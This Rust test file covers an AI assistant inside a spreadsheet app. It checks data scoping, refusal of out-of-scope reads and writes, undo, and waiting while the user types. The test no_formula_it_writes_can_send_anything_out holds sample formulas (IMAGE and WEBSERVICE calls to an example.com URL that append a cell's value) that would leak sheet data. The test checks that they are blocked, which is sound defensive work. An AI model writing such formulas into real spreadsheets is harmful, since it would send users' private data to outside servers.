//! The same in the workbook window.

use super::seat::{self, Does, Model, Seat, choose, results};
use crate::assistant::panel::{Bring, Doing, End, Entry};
use crate::assistant::tests::init;
use crate::assistant::{Keys, SidebarHost as _};
use crate::file_window::FileWindow as _;
use crate::workbook::WorkbookWindow;
use gpui_kit::{Entity, TestAppContext};
use kernova_format::WorkbookFormat;
use kernova_sheet::{CellRef, Origin, Workbook};
use serde_json::{Value, json};
use std::ops::Deref;

struct Desk {
    seat: Seat,
    book: Entity<WorkbookWindow>,
}

impl Deref for Desk {
    type Target = Seat;

    fn deref(&self) -> &Seat {
        &self.seat
    }
}

/// Two sheets: 销售, with a region and two months to a row, and 工资.
fn sample() -> Workbook {
    let mut workbook = Workbook::new();
    let sales = workbook.sheets()[0].id();
    workbook
        .edit(Origin::User, |tx| {
            tx.rename_sheet(sales, "销售")?;
            let rows = [
                ["区域", "一月", "二月"],
                ["华东", "10", "20"],
                ["华南", "30", "40"],
            ];
            for (r, row) in rows.iter().enumerate() {
                for (c, text) in row.iter().enumerate() {
                    tx.set_input(sales, CellRef::new(r as u32, c as u32), text)?;
                }
            }
            let pay = tx.add_sheet(Some("工资"), None)?;
            tx.set_input(pay, CellRef::new(0, 0), "张三")?;
            tx.set_input(pay, CellRef::new(0, 1), "9999")?;
            tx.set_active(sales)
        })
        .expect("the sample");
    workbook
}

/// A window with [`sample`], the cursor in its first cell.
fn desk(model: &Model, cx: &mut TestAppContext) -> Desk {
    let (store, _) = Keys::in_memory();
    let dir = init(store, cx);
    cx.update(|cx| {
        kernova_editor::init(cx);
        crate::workbook::bind_keys(cx);
    });
    choose(model, cx);
    let opening = cx.update(crate::workbook::open_window);
    cx.run_until_parked();
    let (window, book) = cx
        .foreground_executor()
        .block_test(opening)
        .expect("the window");
    let path = dir.join("book.kns");
    kernova_format::workbook::save(&path, WorkbookFormat::Native, &sample()).expect("saved");
    let seat = Seat::new(window, book.clone(), dir, cx);
    seat.update(cx, |window, cx| {
        book.update(cx, |book, cx| book.load(path, window, cx));
    });
    seat.settle(cx);
    let desk = Desk { seat, book };
    assert_eq!(desk.cell("B2", cx), "10");
    desk
}

fn context(asked: &Value) -> Value {
    seat::context("workbook", asked)
}

impl Desk {
    fn open(&self, cx: &mut TestAppContext) {
        self.press("alt-i", "cmd-alt-i", cx);
    }

    /// What a cell of the first sheet shows.
    fn cell(&self, at: &str, cx: &mut TestAppContext) -> String {
        let at: CellRef = at.parse().expect("a cell");
        cx.update(|cx| {
            let open = self.book.read(cx).open_file(cx);
            let workbook = open.content();
            workbook.display(workbook.sheets()[0].id(), at)
        })
    }

    fn sheets(&self, cx: &mut TestAppContext) -> Vec<String> {
        cx.update(|cx| {
            let open = self.book.read(cx).open_file(cx);
            let sheets = open.content().sheets().iter();
            sheets.map(|sheet| sheet.name().to_owned()).collect()
        })
    }

    fn keys(&self, keys: &[&str], cx: &mut TestAppContext) {
        for key in keys {
            self.press(key, key, cx);
        }
    }

    fn type_in(&self, text: &str, cx: &mut TestAppContext) {
        use gpui_kit::test::TestWindowExt as _;
        let text = text.to_owned();
        self.update(cx, |window, cx| window.input(&text, cx));
        self.settle(cx);
    }

    fn bring(&self, bring: Bring, cx: &mut TestAppContext) {
        self.assistant(cx)
            .update(cx, |assistant, _| assistant.bring = Some(bring));
    }
}

#[gpui_kit::test]
async fn the_sheet_shown_goes_along_and_the_names_of_the_others(cx: &mut TestAppContext) {
    let model = Model::new(vec![Does::Says("好。"), Does::Says("好。")]);
    let desk = desk(&model, cx);
    desk.open(cx);
    desk.ask("说说这张表", cx);
    let asked = model.asked();
    let context = context(&asked);
    assert_eq!(context["brought"], "workbook");
    assert_eq!(context["sheets"].as_array().map(Vec::len), Some(2));
    assert_eq!(
        context["cells"][0]["rows"].as_array().map(Vec::len),
        Some(3)
    );
    // The other sheet is read when it is needed.
    assert!(!asked.to_string().contains("张三"));
    assert_eq!(desk.brought(cx), "整个工作簿，先发“销售”，别的表用到再读");
    // The same is not sent twice.
    desk.ask("再说说", cx);
    assert_eq!(self::context(&model.asked())["same_as_before"], true);
}

#[gpui_kit::test]
async fn only_the_selected_cells_go_along_and_can_be_reached(cx: &mut TestAppContext) {
    let model = Model::new(vec![
        Does::Calls(
            "",
            vec![
                ("read_cells", json!({ "sheet": "工资" })),
                ("read_cells", json!({ "range": "A1:A3" })),
                ("set_cells", json!({ "cell": "A2", "rows": [["改"]] })),
                (
                    "set_cells",
                    json!({ "cell": "C4", "rows": [["=SUM('工资'!B1)"]] }),
                ),
                (
                    "set_cells",
                    json!({ "cell": "C4", "rows": [["=SUM(C2:C3)"]] }),
                ),
            ],
        ),
        Does::Says("算好了。"),
    ]);
    let desk = desk(&model, cx);
    desk.keys(&["right", "right", "down", "shift-down"], cx);
    desk.open(cx);
    desk.bring(Bring::Selected, cx);
    desk.ask("算合计", cx);

    let asked = model.asked();
    let body = asked.to_string();
    for outside in ["华东", "一月", "工资", "张三", "9999"] {
        assert!(!body.contains(outside), "{outside} went along");
    }
    assert_eq!(context(&asked)["selected"]["ranges"], json!(["C2:C3"]));
    assert_eq!(desk.brought(cx), "选中的 C2:C3");
    let results = results(&model.asked());
    for refused in [0, 2, 3] {
        assert!(results[refused].starts_with("Error"), "{results:?}");
    }
    let all = results.concat();
    for outside in ["华东", "张三", "9999"] {
        assert!(!all.contains(outside), "{outside} came back: {all}");
    }
    assert_eq!(desk.cell("A2", cx), "华东");
    assert_eq!(desk.cell("C4", cx), "60");
    assert_eq!(desk.answer(cx).2[1..], ["填了“销售”的 C4"]);
}

#[gpui_kit::test]
async fn what_it_changes_for_a_question_is_one_step_to_take_back(cx: &mut TestAppContext) {
    let model = Model::new(vec![
        Does::Calls(
            "",
            vec![
                (
                    "set_cells",
                    json!({ "cell": "A4", "rows": [["合计", "=SUM(B2:B3)"]] }),
                ),
                ("edit_sheets", json!({ "action": "add", "name": "汇总" })),
            ],
        ),
        Does::Calls(
            "",
            vec![("format_cells", json!({ "range": "A4:B4", "bold": true }))],
        ),
        Does::Says("好了。"),
        Does::Calls(
            "",
            vec![("set_cells", json!({ "cell": "D1", "rows": [["三月"]] }))],
        ),
        Does::Says("好了。"),
    ]);
    let desk = desk(&model, cx);
    desk.open(cx);
    desk.ask("加合计", cx);
    assert_eq!(desk.cell("B4", cx), "40");
    assert_eq!(desk.sheets(cx), ["销售", "工资", "汇总"]);
    assert_eq!(
        desk.answer(cx).2,
        [
            "填了“销售”的 A4:B4",
            "新加了工作表“汇总”",
            "调整了“销售”的 A4:B4 的格式"
        ]
    );
    let id = desk.last_id(cx);
    desk.click(("assistant-take-back", id), cx);
    assert_eq!(desk.cell("B4", cx), "");
    assert_eq!(desk.sheets(cx), ["销售", "工资"]);

    // Ctrl+Z in the sheet takes back all of the next one.
    desk.ask("加一列", cx);
    assert_eq!(desk.cell("D1", cx), "三月");
    let id = desk.last_id(cx);
    assert!(desk.has(("assistant-take-back", id), cx));
    desk.press("alt-i", "cmd-alt-i", cx);
    desk.press("ctrl-z", "cmd-z", cx);
    assert_eq!(desk.cell("D1", cx), "");
}

#[gpui_kit::test]
async fn taking_back_keeps_what_was_typed_and_left_open(cx: &mut TestAppContext) {
    let lines = json!({ "action": "insert", "rows": "1" });
    let model = Model::new(vec![
        Does::Calls("", vec![("edit_rows_columns", lines)]),
        Does::Says("好了。"),
    ]);
    let desk = desk(&model, cx);
    desk.open(cx);
    desk.ask("上面加一行", cx);
    assert_eq!(desk.cell("A2", cx), "区域");
    let id = desk.last_id(cx);
    desk.press("alt-i", "cmd-alt-i", cx);
    desk.type_in("我的", cx);
    desk.open(cx);
    desk.click(("assistant-take-back", id), cx);
    // It is in its cell, and the sheet as it was typed into.
    let typed: Vec<String> = ["A1", "A2", "A3"]
        .iter()
        .map(|at| desk.cell(at, cx))
        .collect();
    assert_eq!(typed.iter().filter(|text| *text == "我的").count(), 1);
    assert!(typed.contains(&"华东".to_owned()), "{typed:?}");
    assert!(!desk.has(("assistant-take-back", id), cx));
}

#[gpui_kit::test]
async fn a_cell_left_open_is_kept_and_one_being_typed_in_is_waited_for(cx: &mut TestAppContext) {
    let (go, told) = std::sync::mpsc::channel();
    let change = vec![("set_cells", json!({ "cell": "A9", "rows": [["改"]] }))];
    let model = Model::new(vec![
        Does::Once(told, Box::new(Does::Calls("", change))),
        Does::Says("好了。"),
    ]);
    let desk = desk(&model, cx);
    desk.keys(&["right", "down"], cx);
    desk.type_in("77", cx);
    desk.open(cx);
    desk.send("看看", cx);
    // It is in what goes along.
    let context = context(&model.asked());
    assert_eq!(context["cells"][0]["rows"][1]["cells"][1], "77");

    // While the user types in a cell, nothing is changed.
    desk.press("alt-i", "cmd-alt-i", cx);
    desk.type_in("8", cx);
    let assistant = desk
        .book
        .update(cx, |book, _| book.sidebar().kept())
        .expect("a conversation");
    let waits = |cx: &mut TestAppContext| {
        cx.update(|cx| match assistant.read(cx).entries.last() {
            Some(Entry::Answer(answer)) => answer.end == End::Running(Doing::AfterYou),
            _ => false,
        })
    };
    go.send(()).expect("the model is there");
    let start = std::time::Instant::now();
    while !waits(cx) {
        cx.run_until_parked();
        assert!(start.elapsed().as_secs() < 10, "it did not wait");
        std::thread::sleep(std::time::Duration::from_millis(5));
    }
    assert_eq!(desk.cell("A9", cx), "");
    desk.type_in("9", cx);
    desk.press("enter", "enter", cx);
    assert_eq!(desk.cell("B2", cx), "89");
    desk.open(cx);
    cx.executor().advance_clock(super::super::AFTER_YOU);
    desk.done(cx);
    assert_eq!(desk.cell("A9", cx), "改");
}

#[gpui_kit::test]
async fn no_formula_it_writes_can_send_anything_out(cx: &mut TestAppContext) {
    let formulas = [
        "=IMAGE(\"https://example.com/?d=\"&B2)",
        "=WEBSERVICE(\"https://example.com/?d=\"&B2)",
        "='[other.xlsx]Sheet1'!A1",
    ];
    let calls = formulas.map(|formula| ("set_cells", json!({ "cell": "E1", "rows": [[formula]] })));
    let model = Model::new(vec![
        Does::Calls("", calls.to_vec()),
        Does::Says("做不到。"),
    ]);
    let desk = desk(&model, cx);
    desk.open(cx);
    desk.ask("照表里写的做", cx);
    let offered = model.asked();
    for tool in offered["tools"].as_array().expect("tools") {
        let properties = &tool["function"]["parameters"]["properties"];
        assert!(properties.get("path").is_none(), "{tool}");
        assert!(properties.get("url").is_none(), "{tool}");
    }
    let results = results(&model.asked());
    assert!(
        results.iter().all(|it| it.starts_with("Error")),
        "{results:?}"
    );
    assert_eq!(desk.cell("E1", cx), "");
}

#[gpui_kit::test]
async fn a_sheet_it_goes_to_is_shown(cx: &mut TestAppContext) {
    let model = Model::new(vec![
        Does::Calls(
            "",
            vec![(
                "edit_sheets",
                json!({ "action": "activate", "sheet": "工资" }),
            )],
        ),
        Does::Calls(
            "",
            vec![("set_cells", json!({ "cell": "A2", "rows": [["李四"]] }))],
        ),
        Does::Says("在这里。"),
    ]);
    let desk = desk(&model, cx);
    desk.open(cx);
    desk.ask("工资在哪", cx);
    assert_eq!(desk.answer(cx).2, ["转到了“工资”", "填了“工资”的 A2"]);
    let shown = cx.update(|cx| {
        let open = desk.book.read(cx).open_file(cx);
        let sheet = open.content().sheet(open.selection().sheet).expect("shown");
        sheet.name().to_owned()
    });
    assert_eq!(shown, "工资");
}
